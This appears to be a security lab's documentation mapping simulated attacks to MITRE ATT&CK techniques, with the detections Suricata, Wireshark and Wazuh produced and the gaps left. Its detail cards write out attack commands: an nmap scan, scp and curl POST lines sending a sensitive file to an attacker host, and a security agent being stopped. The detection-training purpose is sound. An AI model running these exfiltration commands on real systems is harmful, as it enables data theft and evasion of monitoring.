# 🗺️ MITRE ATT&CK Mapping — ShadowSOC Lab

Full mapping of every attack technique simulated in this lab to the MITRE ATT&CK framework.

---

## Attack Chain Overview

```
Initial Access → Discovery → Collection → Exfiltration → Defense Evasion
```

---

## Complete MITRE ATT&CK Mapping Table

| # | Attack Simulated | Tool Used | MITRE Tactic | MITRE Technique | Technique ID | Detection Source |
|---|---|---|---|---|---|---|
| 1 | ICMP ping reconnaissance | `ping` | Reconnaissance | Remote System Discovery | T1018 | Suricata fast.log |
| 2 | Network port scan | `nmap -sV` | Discovery | Network Service Discovery | T1046 | Wireshark SYN filter |
| 3 | SSH service fingerprinting | `nmap -sV` | Discovery | Network Service Discovery | T1046 | Wireshark SSH banner |
| 4 | SCP file exfiltration | `scp` | Exfiltration | Exfiltration Over Alternative Protocol | T1048 | Suricata SSH rule |
| 5 | SCP via SSH channel | `scp` | Exfiltration | Exfiltration Over Unencrypted/Obfuscated Non-C2 Protocol | T1048.003 | Wireshark SSH filter |
| 6 | HTTP POST file upload | `curl -X POST` | Exfiltration | Exfiltration Over Unencrypted HTTP | T1048.002 | Suricata HTTP rule |
| 7 | Python web server listener | `python3 -m http.server` | Command & Control | Application Layer Protocol: Web Protocols | T1071.001 | Wireshark HTTP filter |
| 8 | PAM login session | SSH login | Initial Access | Valid Accounts | T1078 | Wazuh Event 5501 |
| 9 | Sudo privilege escalation | `sudo` commands | Privilege Escalation | Abuse Elevation Control Mechanism: Sudo | T1548.003 | Wazuh Event 5402 |
| 10 | Wazuh agent stop/restart | systemctl | Defense Evasion | Impair Defenses: Disable or Modify Tools | T1562.001 | Wazuh Event 506 |
| 11 | Sensitive file access | `scp company.txt` | Collection | Data from Local System | T1005 | Wazuh FIM (if configured) |
| 12 | Repeated exfiltration | Multiple `scp` calls | Exfiltration | Automated Exfiltration | T1020 | Suricata SSH repeated |

---

## Tactic Summary

| MITRE Tactic | Techniques Used |
|---|---|
| Reconnaissance | T1018, T1046 |
| Discovery | T1046 |
| Collection | T1005 |
| Exfiltration | T1048, T1048.002, T1048.003, T1020 |
| Command & Control | T1071.001 |
| Initial Access | T1078 |
| Privilege Escalation | T1548.003 |
| Defense Evasion | T1562.001 |

---

## Technique Detail Cards

### T1018 — Remote System Discovery

**Tactic:** Reconnaissance / Discovery
**Subtechnique:** N/A
**Tool used:** `ping 192.168.122.80`
**What it does:** Identifies live hosts on the network using ICMP.
**Wazuh/Suricata detection:** Suricata rule `ICMP Ping Detected` (SID 1000001)
**Real-world context:** First step in any attack — confirm the target is alive before scanning.

---

### T1046 — Network Service Discovery

**Tactic:** Discovery
**Tool used:** `nmap -sV 192.168.122.80`
**What it does:** Enumerates open ports and identifies running services and versions.
**Detection:** Wireshark `tcp.flags.syn==1` — 1022 SYN packets in 0.22 seconds
**Result in lab:** Discovered SSH port 22, OpenSSH 8.9p1, Ubuntu OS
**Real-world context:** Attacker builds a map of what services are available to attack.

---

### T1048 / T1048.003 — Exfiltration Over Alternative Protocol (SSH)

**Tactic:** Exfiltration
**Tool used:** `scp ~/sensitive_data/company.txt kali@192.168.122.67:/home/kali/`
**What it does:** Uses SSH's SCP protocol to copy files from victim to attacker.
**Detection:** Suricata `SSH Connection Detected` (SID 1000005), Wireshark SSH filter (28 packets)
**Key forensic artifact:** SSHv2 handshake captured, server banner in plaintext, session timing visible
**Real-world context:** One of the most common real-world exfiltration techniques because SSH is often allowed outbound.

---

### T1048.002 — Exfiltration Over Unencrypted HTTP

**Tactic:** Exfiltration
**Tool used:** `curl -X POST -F "file=@company.txt" http://192.168.122.67:8080`
**What it does:** Sends file content as HTTP multipart form data to attacker's web server.
**Detection:** Suricata `Possible Data Exfiltration` (SID 100001), Wireshark HTTP filter (Frame 2280)
**Key forensic artifact:** POST content partially visible in plaintext — `Content-Disposition: form-data`
**Real-world context:** Used by malware that "phones home" over HTTP to blend with web traffic.

---

### T1078 — Valid Accounts

**Tactic:** Initial Access / Privilege Escalation / Defense Evasion / Persistence
**Wazuh Event:** 5501 — PAM Login session opened
**MITRE description:** Attacker uses legitimate credentials to authenticate — blends with normal user activity.
**Detection in lab:** Wazuh automatically tagged SSH login sessions with T1078
**Real-world context:** After credential theft, attackers use real accounts to avoid detection.

---

### T1548.003 — Abuse Elevation: Sudo

**Tactic:** Privilege Escalation / Defense Evasion
**Wazuh Event:** 5402 — Successful sudo to ROOT executed
**What triggers it:** Running `sudo` commands on the Ubuntu victim machine
**Detection in lab:** Wazuh auto-detected and tagged with T1548.003
**Real-world context:** Attackers use sudo to gain root access without cracking the root password.

---

### T1562.001 — Impair Defenses: Disable or Modify Tools

**Tactic:** Defense Evasion
**Wazuh Event:** 506 — Wazuh agent stopped
**What triggers it:** `sudo systemctl restart wazuh-agent` during configuration
**Detection in lab:** Wazuh detected its own agent stopping and tagged it as defense evasion
**Real-world context:** Attackers disable antivirus, EDR, or SIEM agents before executing malicious actions.

---

## Detection Coverage Heatmap

```
Tactic              Coverage
─────────────────────────────────────────────────
Reconnaissance    ████████████  HIGH   (Suricata ICMP)
Discovery         ████████████  HIGH   (Wireshark SYN)
Collection        ████░░░░░░░░  LOW    (FIM optional)
Exfiltration      ████████████  HIGH   (Suricata + Wireshark)
Command & Control ████████░░░░  MEDIUM (Wireshark HTTP)
Initial Access    ████████████  HIGH   (Wazuh PAM)
Priv Escalation   ████████████  HIGH   (Wazuh sudo)
Defense Evasion   ████████████  HIGH   (Wazuh agent stop)
─────────────────────────────────────────────────
Overall           HIGH — 7 of 8 tactics detected
```

---

## Detection Gaps

| Gap | Why | Future Fix |
|---|---|---|
| Collection (T1005) not alerted | FIM not configured for `sensitive_data/` folder | Add directory to `<syscheck>` in ossec.conf |
| Encrypted SSH payload | SSH content not inspectable | Deploy SSH session recording |
| DNS exfiltration | Not simulated in this phase | Add `dnscat2` simulation in Phase 2 |
| Beaconing/C2 traffic | Not simulated | Add periodic `curl` loop simulation |

---

## References

- [MITRE ATT&CK Enterprise Matrix](https://attack.mitre.org/matrices/enterprise/)
- [T1048 — Exfiltration Over Alternative Protocol](https://attack.mitre.org/techniques/T1048/)
- [T1046 — Network Service Discovery](https://attack.mitre.org/techniques/T1046/)
- [T1078 — Valid Accounts](https://attack.mitre.org/techniques/T1078/)
- [T1548 — Abuse Elevation Control Mechanism](https://attack.mitre.org/techniques/T1548/)
- [T1562 — Impair Defenses](https://attack.mitre.org/techniques/T1562/)
